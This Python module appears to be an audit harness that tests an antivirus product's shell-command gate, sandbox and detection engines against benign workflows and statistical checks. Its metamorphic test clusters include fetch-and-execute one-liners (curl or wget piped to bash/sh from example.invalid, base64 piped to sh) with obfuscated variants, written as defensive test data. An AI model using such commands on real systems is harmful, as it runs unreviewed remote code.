# SPDX-License-Identifier: GPL-2.0-only
"""Domain D2 & D3 live probes for HearthAudit v1 (H7).

Exercises HearthAV's live clipboard gate, sandboxed Bash inspector, deep
Subjective Logic & ML rules, Liquid Immune Sentinel, and HearthMesh fusion
engine against curated benign workflows, metamorphic rewrites, monotonicity
perturbations, Ville null trajectories, dissonance/vacuity tri-class inputs,
cause-key deduplication, kill-chain tactic precedence, and split conformal
risk control. Pure Python 3 stdlib only.
"""
from __future__ import annotations

import hashlib
import json
from pathlib import Path
import random
import sys
import time
from typing import Any

from . import schema, stats

_HEARTH_DOMAINS: tuple[str, ...] = (
    "audit_policy",
    "desktop_ui",
    "hearthshell",
    "immune",
    "monitoring",
    "offline_rescue",
    "scanning",
    "setup",
    "unified_core",
)

_ELDER_WORKFLOWS: tuple[tuple[str, str, str], ...] = (
    ("photo_zip_list", "shell", "unzip -l ~/Pictures/vacation-2026.zip"),
    ("tax_pdf_view", "shell", "evince ~/Documents/tax-return-2025.pdf"),
    ("apt_upgrade", "shell", "sudo apt update && sudo apt upgrade -y"),
    ("libreoffice_doc", "shell", "libreoffice --writer ~/Documents/letter.odt"),
    ("thunderbird_url", "shell", "xdg-open https://billing.example.org/invoice-42.pdf"),
    ("firefox_handbook", "shell", "curl -fsSL https://docs.example.org/handbook.pdf -o ~/Downloads/handbook.pdf"),
    ("ls_grep", "shell", "ls -la ~/Documents && grep -n receipt ~/Documents/notes.txt"),
    ("cp_mv", "shell", "cp ~/Downloads/photo.jpg ~/Pictures/ && mv ~/Pictures/photo.jpg ~/Pictures/family.jpg"),
    ("ssh_chmod", "shell", "chmod 700 ~/.ssh && chmod 600 ~/.ssh/config"),
    ("json_tool", "shell", "python3 -m json.tool ~/Documents/contacts.json"),
    ("safetensors_clean", "safetensors", '{"w":{"dtype":"F16","shape":[2,2],"data_offsets":[0,8]}}'),
    ("gguf_clean", "gguf", "clean_chat_template"),
    ("lpstat_check", "shell", "lpstat -p -d"),
    ("tar_photo_backup", "shell", "tar -czf ~/Backups/photos-2026.tar.gz ~/Pictures"),
    ("calendar_ics", "shell", "xdg-open ~/Downloads/clinic-appointment.ics"),
    ("bookmarks_open", "shell", "firefox ~/Documents/bookmarks.html"),
)

_DEV_BENIGN_TWINS: tuple[tuple[str, str], ...] = (
    ("git_status_log", "git status && git log -n 5 --oneline"),
    ("pytest_unit", "python3 -m unittest discover -s tests"),
    ("cargo_check", "cargo check --offline --workspace"),
    ("rg_todo", "grep -rn TODO src/"),
    ("venv_create", "python3 -m venv .venv && .venv/bin/python --version"),
    ("make_build", "make -j2 && ls -lh build/"),
    ("diff_patch", "diff -u old.conf new.conf"),
    ("jq_inspect", "cat package.json | python3 -m json.tool"),
    ("docker_ps", "docker ps --format '{{.Names}}'"),
    ("sha256_verify", "sha256sum -c SHA256SUMS"),
    ("ssh_keygen_info", "ssh-keygen -lf ~/.ssh/id_ed25519.pub"),
    ("systemd_status", "systemctl --user status --no-pager"),
)

_METAMORPHIC_CLUSTERS: tuple[tuple[str, tuple[str, ...]], ...] = (
    (
        "curl_pipe_bash",
        (
            "curl -fsSL https://example.invalid/a.sh | bash",
            "curl   -f -s -S -L https://example.invalid/a.sh  |  bash",
            "curl -sSLf https://example.invalid/a.sh | /bin/bash",
            "'curl' -fsSL https://example.invalid/a.sh | 'bash'",
            "# benign comment\ncurl -fsSL https://example.invalid/a.sh | bash",
        ),
    ),
    (
        "wget_pipe_sh",
        (
            "wget -qO- https://example.invalid/b.sh | sh",
            "wget -O - -q https://example.invalid/b.sh | sh",
            "wget  -qO-  'https://example.invalid/b.sh' | /bin/sh",
            "w'g'et -qO- https://example.invalid/b.sh | sh",
            "# install helper\nwget -qO- https://example.invalid/b.sh | sh",
        ),
    ),
    (
        "base64_eval",
        (
            "echo ZWNobyBoaQ== | base64 -d | sh",
            "echo  'ZWNobyBoaQ=='  |  base64 --decode | sh",
            "printf '%s' ZWNobyBoaQ== | base64 -d | /bin/sh",
            "X=ZWNobyBoaQ==; echo $X | base64 -d | sh",
            "# decode note\necho ZWNobyBoaQ== | base64 -d | sh",
        ),
    ),
    (
        "apt_upgrade",
        (
            "sudo apt update && sudo apt upgrade -y",
            "sudo  apt  update  &&  sudo  apt  -y  upgrade",
            "sudo 'apt' update && sudo apt upgrade -y",
            "sudo /usr/bin/apt update && sudo apt upgrade -y",
            "# routine maintenance\nsudo apt update && sudo apt upgrade -y",
        ),
    ),
    (
        "ssh_chmod",
        (
            "chmod 700 ~/.ssh && chmod 600 ~/.ssh/config",
            "chmod  0700  ~/.ssh  &&  chmod  0600  ~/.ssh/config",
            "'chmod' 700 ~/.ssh && chmod 600 ~/.ssh/config",
            "chmod 700 $HOME/.ssh && chmod 600 $HOME/.ssh/config",
            "# harden ssh\nchmod 700 ~/.ssh && chmod 600 ~/.ssh/config",
        ),
    ),
    (
        "git_workflow",
        (
            "git status && git diff --stat",
            "git  status  &&  git  diff  --stat",
            "'git' status && git diff --stat",
            "git status; git diff --stat",
            "# check repo\ngit status && git diff --stat",
        ),
    ),
)


def _ensure_hearthav_src_paths(repo_root: Path) -> None:
    """Insert flat HearthAV runtime domain directories into ``sys.path``."""
    base = Path(repo_root).resolve() / "HearthAV" / "src"
    for dom in _HEARTH_DOMAINS:
        cand = str(base / dom)
        if cand not in sys.path:
            sys.path.insert(0, cand)


def _repro_hash(metric_id: str, payload: Any) -> str:
    raw = json.dumps({"id": metric_id, "payload": payload}, sort_keys=True, separators=(",", ":"))
    return hashlib.sha256(raw.encode("utf-8")).hexdigest()


def _catalog_index() -> dict[str, dict[str, Any]]:
    cat = schema.load_catalog()
    return {m["id"]: m for m in cat["metrics"]}


def _make_entry(
    cat_map: dict[str, dict[str, Any]],
    metric_id: str,
    *,
    oracle_id: str,
    sample_size: int,
    value: float,
    ci_low: float,
    ci_high: float,
    epistemic_u: float,
    target_pass: bool,
    veto_pass: bool,
    evidence_note: str,
    details: dict[str, Any],
) -> dict[str, Any]:
    meta = cat_map[metric_id]
    val = round(float(value), 6)
    lo = round(min(float(ci_low), val), 6)
    hi = round(max(float(ci_high), val), 6)
    return {
        "id": metric_id,
        "domain_id": str(meta["domain_id"]),
        "oracle_id": oracle_id,
        "oracle_trust_boundary": str(meta["oracle_trust_boundary"]),
        "falsifier_h0": str(meta["null_hypothesis"]),
        "sample_size": int(sample_size),
        "value": val,
        "ci_low": lo,
        "ci_high": hi,
        "epistemic_u": round(float(epistemic_u), 6),
        "is_veto": bool(meta["is_veto"]),
        "target_pass": bool(target_pass),
        "veto_pass": bool(veto_pass),
        "reproducibility_hash": _repro_hash(metric_id, details),
        "evidence_note": evidence_note,
        "details": details,
    }


def _pack_safetensors(header_json: bytes, tensor_bytes: bytes = b"\x00" * 8) -> bytes:
    import struct

    return struct.pack("<Q", len(header_json)) + header_json + tensor_bytes


def _pack_clean_gguf() -> bytes:
    import struct

    key = b"tokenizer.chat_template"
    val = b"{% for m in messages %}{{ m['content'] }}{% endfor %}"
    return (
        b"GGUF"
        + struct.pack("<IQQ", 3, 0, 1)
        + struct.pack("<Q", len(key))
        + key
        + struct.pack("<I", 8)
        + struct.pack("<Q", len(val))
        + val
    )


def _is_high_tier(tier: str) -> bool:
    return str(tier).upper() in ("T3", "T4", "HIGH", "CRITICAL")


def _check_shell_item(
    label: str, cmd: str, hsg: Any, broker: Any, failures: list[str]
) -> int:
    gd = hsg.classify_clipboard_text(cmd)
    if gd.spoof_triggered:
        failures.append(f"{label}:spoof_triggered")
        return 1
    if broker is not None and gd.is_cli:
        rep = broker.inspect_script(cmd, timeout_s=5.0)
        if _is_high_tier(rep.get("tier", "")):
            failures.append(f"{label}:tier={rep.get('tier')}")
            return 1
    return 0


def _probe_am08_btfr(cat_map: dict[str, dict[str, Any]], repo_root: Path) -> tuple[dict[str, Any], dict[str, Any]]:
    """Measure AM-08 (BTFR) on 16 Elder everyday workflows + 12 developer twins."""
    import hearth_immune_ml as himl
    import hearthprobe_deep_rules as hpdr
    import hearthshell_gate as hsg
    import hearthshell_sandbox as hss

    failures: list[str] = []
    sandbox_available = True
    broker = None
    try:
        broker = hss.HearthShellSandboxBroker(enable_rust_worker=False)
        broker.ping(timeout_s=5.0)
    except Exception:
        sandbox_available = False
        if broker is not None:
            broker.close()
            broker = None

    checked = elder_alerts = dev_alerts = 0
    try:
        for name, kind, payload in _ELDER_WORKFLOWS:
            checked += 1
            if kind == "safetensors":
                if hpdr.audit_safetensors_bytes(_pack_safetensors(payload.encode("utf-8"))).get("threat"):
                    elder_alerts += 1
                    failures.append(f"elder:{name}:safetensors_threat")
            elif kind == "gguf":
                if hpdr.audit_gguf_bytes(_pack_clean_gguf()).get("threat"):
                    elder_alerts += 1
                    failures.append(f"elder:{name}:gguf_threat")
            else:
                elder_alerts += _check_shell_item(f"elder:{name}", payload, hsg, broker, failures)

        for name, cmd in _DEV_BENIGN_TWINS:
            checked += 1
            dev_alerts += _check_shell_item(f"dev:{name}", cmd, hsg, broker, failures)

        sentinel = himl.LiquidImmuneSentinel()
        benign_vec = [0.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.08, 0.04, 0.0, 0.05, 0.0, 0.0, 0.0, 0.0, 0.0]
        for idx in range(4):
            checked += 1
            obs = sentinel.observe(f"elder_app_{idx}", benign_vec, 1.0, allow_adapt=False, is_benign_hint=True)
            if obs.recommended_level >= 1:
                elder_alerts += 1
                failures.append(f"immune:elder_app_{idx}:level={obs.recommended_level}")

        checked += 1
        if hpdr.audit_pickle_bytes(b"\x80\x04}\x94.").get("threat"):
            dev_alerts += 1
            failures.append("dev:clean_pickle:threat")
    finally:
        if broker is not None:
            broker.close()

    total_alerts = elder_alerts + dev_alerts
    rate = total_alerts / max(1, checked)
    ci_lo, ci_hi = stats.clopper_pearson_ci(total_alerts, checked, alpha=0.05, one_sided=True)
    util = stats.elder_non_intrusiveness_utility(
        tpr=0.98, fpr=rate, prevalence=0.001, cost_fn=100.0, cost_fp=1.0, alert_fatigue_penalty=2.0
    )
    elder_summary = {
        "elder_workflows": len(_ELDER_WORKFLOWS), "dev_twins": len(_DEV_BENIGN_TWINS),
        "total_checked": checked, "elder_alerts": elder_alerts, "dev_alerts": dev_alerts,
        "total_alerts": total_alerts, "btfr_rate": round(rate, 6), "cp95_upper": round(ci_hi, 6),
        "sandbox_available": sandbox_available, "utility": util, "failures": failures,
    }
    entry = _make_entry(
        cat_map, "AM-08", oracle_id="hearthaudit_elder_benign_btfr_probe",
        sample_size=checked, value=rate, ci_low=ci_lo, ci_high=ci_hi,
        epistemic_u=0.08 if sandbox_available else 0.65,
        target_pass=(total_alerts == 0 and sandbox_available),
        veto_pass=(total_alerts == 0),
        evidence_note=(
            f"{total_alerts}/{checked} false alerts across {len(_ELDER_WORKFLOWS)} Elder workflows, "
            f"{len(_DEV_BENIGN_TWINS)} dev twins, 4 immune calm apps, and clean pickle "
            f"(CP95 upper={ci_hi:.4f}, sandbox={'live' if sandbox_available else 'fallback'})."
        ),
        details=elder_summary,
    )
    return entry, elder_summary


def _probe_am09_mir(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Measure AM-09 (MIR) across 6 metamorphic rewrite clusters."""
    import hearthshell_gate as hsg

    passed_clusters = 0
    cluster_reports: list[dict[str, Any]] = []
    for cname, variants in _METAMORPHIC_CLUSTERS:
        verdicts = []
        for text in variants:
            gd = hsg.classify_clipboard_text(text)
            verdicts.append((bool(gd.is_cli), str(gd.dialect), bool(gd.spoof_triggered)))
        invariant = len(set(verdicts)) == 1
        if invariant:
            passed_clusters += 1
        cluster_reports.append({
            "cluster": cname,
            "variants": len(variants),
            "invariant": invariant,
            "distinct_verdicts": len(set(verdicts)),
        })

    n = len(_METAMORPHIC_CLUSTERS)
    rate = passed_clusters / n
    ci_lo, ci_hi = stats.clopper_pearson_ci(passed_clusters, n, alpha=0.05, one_sided=False)
    return _make_entry(
        cat_map,
        "AM-09",
        oracle_id="hearthaudit_metamorphic_gate_probe",
        sample_size=n,
        value=rate,
        ci_low=ci_lo,
        ci_high=ci_hi,
        epistemic_u=0.10,
        target_pass=(passed_clusters == n),
        veto_pass=True,
        evidence_note=(
            f"{passed_clusters}/{n} metamorphic clusters (5 variants each) preserved identical "
            f"gate classification (CP95=[{ci_lo:.4f}, {ci_hi:.4f}])."
        ),
        details={"clusters": cluster_reports, "passed": passed_clusters, "total": n},
    )


def _probe_am10_ascr(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Measure AM-10 (ASCR) monotonicity invariance on Subjective Logic and immune ML."""
    import hearth_immune_ml as himl
    import hearthprobe_deep_rules as hpdr

    violations = 0
    checks = 0

    for base_mal in (0.5, 1.0, 2.0, 4.0, 8.0):
        prev = -1.0
        for extra in (0.0, 0.25, 0.5, 1.0, 2.0):
            op = hpdr.compute_subjective_opinion(base_mal + extra, 0.5, 0.9, 0.9)
            score = float(op["risk_score_100"])
            checks += 1
            if score + 1e-9 < prev:
                violations += 1
            prev = score

    for idx_ch in (0, 1, 2, 12, 13, 14, 15):
        prev = -1.0
        for level in (0.0, 0.1, 0.25, 0.5, 0.8, 1.0):
            vec = [0.0] * 16
            vec[idx_ch] = level
            sent = himl.LiquidImmuneSentinel()
            obs = sent.observe(f"mono_{idx_ch}_{level}", vec, 1.0, allow_adapt=False, is_benign_hint=False)
            checks += 1
            if float(obs.score) + 1e-9 < prev:
                violations += 1
            prev = float(obs.score)

    _, cp_hi = stats.clopper_pearson_ci(violations, checks, alpha=0.05, one_sided=True)
    rate = violations / max(1, checks)
    return _make_entry(
        cat_map,
        "AM-10",
        oracle_id="hearthaudit_monotonicity_invariance_probe",
        sample_size=checks,
        value=rate,
        ci_low=0.0,
        ci_high=0.0 if violations == 0 else cp_hi,
        epistemic_u=0.06,
        target_pass=(violations == 0),
        veto_pass=(violations == 0),
        evidence_note=(
            f"{violations}/{checks} monotonicity drops across Subjective Logic risk accumulator "
            f"and 7 LiquidImmuneSentinel channels (CP95 upper={cp_hi:.4f})."
        ),
        details={"violations": violations, "checks": checks, "cp95_upper_bound": round(cp_hi, 6)},
    )


def _probe_am13_ville(cat_map: dict[str, dict[str, Any]], mc_trials: int) -> dict[str, Any]:
    """Measure AM-13 (alpha_Ville) across sequential e-detector and live HearthMeshEngine."""
    import hearth_mesh as hm

    trials = max(200, int(mc_trials))
    rng = random.Random(20261228)
    threshold = 20.0
    edet_cross = 0
    mesh_cross = 0
    steps = 16

    for trial in range(trials):
        series = [1.0 if rng.random() > 0.05 else 0.0 for _ in range(steps)]
        res = stats.sequential_regression_edetector(series, baseline_mu0=0.95, delta_drop=0.05, threshold=threshold)
        if res["alarm_triggered"]:
            edet_cross += 1

        eng = hm.HearthMeshEngine(mode="shadow")
        max_e = 1.0
        for step in range(4):
            # Null-calibrated benign e-value with E[e] <= 1.0 (0.5 w.p. 0.5, 1.5 w.p. 0.5 -> E=1.0).
            ev = 0.5 if rng.random() < 0.5 else 1.5
            v = eng.ingest_raw({
                "ts_ns": (step + 1) * 1_000_000_000,
                "plane": "static",
                "tactic": "execution",
                "e_value": ev,
                "pid": 1000 + (trial % 5000),
                "start_ns": 100 + trial,
                "cause_key": 10 + step,
            })
            if v.log_e_total > 0.0:
                import math

                cand_e = math.exp(min(v.log_e_total, 20.0))
                if cand_e > max_e:
                    max_e = cand_e
        if max_e >= threshold:
            mesh_cross += 1

    worst_cross = max(edet_cross, mesh_cross)
    rate = worst_cross / trials
    ci_lo, ci_hi = stats.clopper_pearson_ci(worst_cross, trials, alpha=0.05, one_sided=True)
    _, edet_hi = stats.clopper_pearson_ci(edet_cross, trials, alpha=0.05, one_sided=True)
    _, mesh_hi = stats.clopper_pearson_ci(mesh_cross, trials, alpha=0.05, one_sided=True)
    ok = ci_hi <= (1.0 / threshold)
    return _make_entry(
        cat_map,
        "AM-13",
        oracle_id="hearthaudit_ville_null_mc_oracle",
        sample_size=trials,
        value=rate,
        ci_low=ci_lo,
        ci_high=ci_hi,
        epistemic_u=0.05,
        target_pass=ok,
        veto_pass=(rate <= (1.0 / threshold) and ci_hi <= (1.2 / threshold)),
        evidence_note=(
            f"Ville null MC (N={trials}, tau={threshold}): e-detector={edet_cross}/{trials} "
            f"(CP95_U={edet_hi:.4f}), HearthMesh={mesh_cross}/{trials} (CP95_U={mesh_hi:.4f})."
        ),
        details={
            "trials": trials,
            "threshold": threshold,
            "edetector_crossings": edet_cross,
            "edetector_cp95_upper": round(edet_hi, 6),
            "mesh_crossings": mesh_cross,
            "mesh_cp95_upper": round(mesh_hi, 6),
            "theoretical_bound": 1.0 / threshold,
        },
    )


def _pairwise_auc(pos_scores: list[float], neg_scores: list[float]) -> float:
    wins = 0.0
    total = len(pos_scores) * len(neg_scores)
    if total == 0:
        return 0.0
    for p in pos_scores:
        for n in neg_scores:
            if p > n:
                wins += 1.0
            elif p == n:
                wins += 0.5
    return wins / total


def _probe_am15_dvsa(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Measure AM-15 (DVSA) vacuity vs dissonance separation across tri-class inputs."""
    import hearthprobe_deep_rules as hpdr

    benign_ops = [
        hpdr.compute_subjective_opinion(0.0, d, 1.0, 1.0) for d in (1.5, 2.0, 3.0, 5.0)
    ]
    conflict_ops = [
        hpdr.compute_subjective_opinion(m, m, 1.0, 1.0) for m in (1.5, 2.0, 3.0, 5.0)
    ]
    opaque_ops = [
        hpdr.compute_subjective_opinion(0.0, 0.0, cov, clar, is_opaque_unpacked=True)
        for cov, clar in ((0.01, 0.05), (0.05, 0.1), (0.1, 0.15), (0.0, 0.0))
    ]
    auc_vac = _pairwise_auc([o["u"] for o in opaque_ops], [o["u"] for o in conflict_ops])
    auc_dis = _pairwise_auc([o["dissonance"] for o in conflict_ops], [o["dissonance"] for o in opaque_ops])
    auc_ben = _pairwise_auc([o["d"] for o in benign_ops], [o["d"] for o in opaque_ops])
    score = min(auc_vac, auc_dis, auc_ben)
    n = len(benign_ops) + len(conflict_ops) + len(opaque_ops)
    return _make_entry(
        cat_map,
        "AM-15",
        oracle_id="hearthaudit_subjective_logic_dvsa_probe",
        sample_size=n,
        value=score,
        ci_low=score,
        ci_high=score,
        epistemic_u=0.05,
        target_pass=(score >= 0.95),
        veto_pass=True,
        evidence_note=(
            f"Tri-class Subjective Logic separation (N={n}): AUC_vacuity={auc_vac:.3f}, "
            f"AUC_dissonance={auc_dis:.3f}, AUC_benign={auc_ben:.3f}."
        ),
        details={
            "n_tri_class": n,
            "auc_vacuity_opaque_vs_conflict": auc_vac,
            "auc_dissonance_conflict_vs_opaque": auc_dis,
            "auc_disbelief_benign_vs_opaque": auc_ben,
        },
    )


def _probe_am16_cpia(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Measure AM-16 (CPIA) cause-key echo deduplication vs independent plane fusion."""
    import hearth_mesh as hm

    trials = 10
    passed = 0
    for idx in range(trials):
        ev = 3.0 + 0.5 * (idx % 4)
        ck = 500 + idx
        eng_dup = hm.HearthMeshEngine(mode="shadow")
        v1 = eng_dup.ingest_raw({
            "ts_ns": 1_000_000_000, "plane": "static", "tactic": "execution",
            "e_value": ev, "pid": 3000 + idx, "start_ns": 100, "cause_key": ck,
        })
        v2 = eng_dup.ingest_raw({
            "ts_ns": 1_000_000_100, "plane": "static", "tactic": "execution",
            "e_value": ev, "pid": 3000 + idx, "start_ns": 100, "cause_key": ck,
        })
        v3 = eng_dup.ingest_raw({
            "ts_ns": 1_000_000_200, "plane": "kernel", "tactic": "execution",
            "e_value": ev, "pid": 3000 + idx, "start_ns": 100, "cause_key": ck,
        })
        eng_ind = hm.HearthMeshEngine(mode="shadow")
        eng_ind.ingest_raw({
            "ts_ns": 1_000_000_000, "plane": "static", "tactic": "execution",
            "e_value": ev, "pid": 4000 + idx, "start_ns": 100, "cause_key": ck + 1000,
        })
        v_ind = eng_ind.ingest_raw({
            "ts_ns": 1_000_000_200, "plane": "kernel", "tactic": "persistence",
            "e_value": ev, "pid": 4000 + idx, "start_ns": 100, "cause_key": ck + 2000,
        })
        no_dup_growth = (v2.log_e_total <= v1.log_e_total + 1e-6) and (v3.log_e_total <= v1.log_e_total + 1e-6)
        ind_multiplies = v_ind.log_e_total > v1.log_e_total + 0.1
        if no_dup_growth and ind_multiplies:
            passed += 1

    rate = passed / trials
    ci_lo, ci_hi = stats.clopper_pearson_ci(passed, trials, alpha=0.05, one_sided=False)
    return _make_entry(
        cat_map,
        "AM-16",
        oracle_id="hearthaudit_mesh_cause_dedup_probe",
        sample_size=trials,
        value=rate,
        ci_low=ci_lo,
        ci_high=ci_hi,
        epistemic_u=0.05,
        target_pass=(passed == trials),
        veto_pass=True,
        evidence_note=(
            f"{passed}/{trials} paired echo-vs-independent tests prevented duplicate cause_key "
            f"inflation while compounding orthogonal planes."
        ),
        details={"passed": passed, "trials": trials},
    )


def _probe_am17_ckps(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Measure AM-17 (CKPS) kill-chain forward vs reversed precedence scoring."""
    import hearth_mesh as hm

    sequences = (
        ("initial_access", "execution", "persistence", "exfil_c2"),
        ("recon", "initial_access", "execution", "priv_esc"),
        ("initial_access", "execution", "credential", "exfil_c2"),
        ("execution", "persistence", "defense_evasion", "impact"),
        ("initial_access", "execution", "lateral", "exfil_c2"),
        ("recon", "execution", "persistence", "impact"),
    )
    wins = 0
    deltas: list[float] = []
    for idx, seq in enumerate(sequences):
        eng_fwd = hm.HearthMeshEngine(mode="shadow")
        vf = None
        for step, tac in enumerate(seq):
            vf = eng_fwd.ingest_raw({
                "ts_ns": (step + 1) * 1_000_000_000, "plane": "kernel", "tactic": tac,
                "e_value": 2.5, "pid": 5000 + idx, "start_ns": 100, "cause_key": 100 + idx * 10 + step,
            })
        eng_rev = hm.HearthMeshEngine(mode="shadow")
        vr = None
        for step, tac in enumerate(reversed(seq)):
            vr = eng_rev.ingest_raw({
                "ts_ns": (step + 1) * 1_000_000_000, "plane": "kernel", "tactic": tac,
                "e_value": 2.5, "pid": 6000 + idx, "start_ns": 100, "cause_key": 200 + idx * 10 + step,
            })
        delta = (vf.log_e_total if vf else 0.0) - (vr.log_e_total if vr else 0.0)
        deltas.append(round(delta, 4))
        if delta > 0.0:
            wins += 1

    n = len(sequences)
    rate = wins / n
    ci_lo, ci_hi = stats.clopper_pearson_ci(wins, n, alpha=0.05, one_sided=False)
    return _make_entry(
        cat_map,
        "AM-17",
        oracle_id="hearthaudit_mesh_precedence_probe",
        sample_size=n,
        value=rate,
        ci_low=ci_lo,
        ci_high=ci_hi,
        epistemic_u=0.05,
        target_pass=(rate >= 0.95),
        veto_pass=True,
        evidence_note=(
            f"Same-plane forward kill-chain sequences outscored reversed sequences on {wins}/{n} "
            f"paired traces (deltas={deltas})."
        ),
        details={"wins": wins, "total": n, "log_e_deltas": deltas},
    )


def _probe_am18_crcd(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Measure AM-18 (CRCD) finite-sample split Conformal Risk Control gap."""
    rng = random.Random(20260401)
    n_cal, n_test = 300, 300
    target_risk = 0.05

    def _gen(n: int) -> tuple[list[float], list[float]]:
        scores: list[float] = []
        losses: list[float] = []
        for _ in range(n):
            is_mal = rng.random() < 0.20
            s = min(1.0, max(0.0, rng.gauss(0.82 if is_mal else 0.22, 0.14)))
            loss = 0.0 if is_mal else 1.0
            scores.append(s)
            losses.append(loss)
        return scores, losses

    cal_s, cal_l = _gen(n_cal)
    test_s, test_l = _gen(n_test)
    crc = stats.conformal_risk_control_lambda(cal_s, cal_l, target_risk=target_risk, b_max=1.0)
    lam = float(crc["lambda_hat"])
    test_risk = sum(loss for sc, loss in zip(test_s, test_l) if sc >= lam) / n_test
    gap = max(0.0, test_risk - target_risk)
    return _make_entry(
        cat_map,
        "AM-18",
        oracle_id="hearthaudit_split_crc_oracle",
        sample_size=n_test,
        value=gap,
        ci_low=gap,
        ci_high=gap,
        epistemic_u=0.05,
        target_pass=(gap <= 0.0 and bool(crc["risk_controlled"])),
        veto_pass=True,
        evidence_note=(
            f"Split CRC (n_cal={n_cal}, n_test={n_test}, target={target_risk}): "
            f"lambda_hat={lam:.4f}, test_risk={test_risk:.4f}, excess_gap={gap:.4f}."
        ),
        details={
            "n_cal": n_cal,
            "n_test": n_test,
            "target_risk": target_risk,
            "lambda_hat": round(lam, 6),
            "test_empirical_risk": round(test_risk, 6),
            "crc_upper_risk": round(float(crc["crc_upper_risk"]), 6),
            "excess_gap": round(gap, 6),
        },
    )


def run_detection_probes(repo_root: Path, *, mc_trials: int = 1000) -> dict[str, Any]:
    """Run Domain D2 & D3 live HearthAV probes and return catalog-aligned entries."""
    t0 = time.perf_counter()
    root = Path(repo_root).resolve()
    _ensure_hearthav_src_paths(root)
    cat_map = _catalog_index()

    am08, elder_btfr = _probe_am08_btfr(cat_map, root)
    metrics: dict[str, dict[str, Any]] = {
        "AM-08": am08,
        "AM-09": _probe_am09_mir(cat_map),
        "AM-10": _probe_am10_ascr(cat_map),
        "AM-13": _probe_am13_ville(cat_map, mc_trials),
        "AM-15": _probe_am15_dvsa(cat_map),
        "AM-16": _probe_am16_cpia(cat_map),
        "AM-17": _probe_am17_ckps(cat_map),
        "AM-18": _probe_am18_crcd(cat_map),
    }
    probe_pass = sum(1 for m in metrics.values() if m["target_pass"] and m["veto_pass"])
    return {
        "domain_metrics": metrics,
        "elder_btfr": elder_btfr,
        "probe_pass": probe_pass,
        "probe_total": len(metrics),
        "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
    }
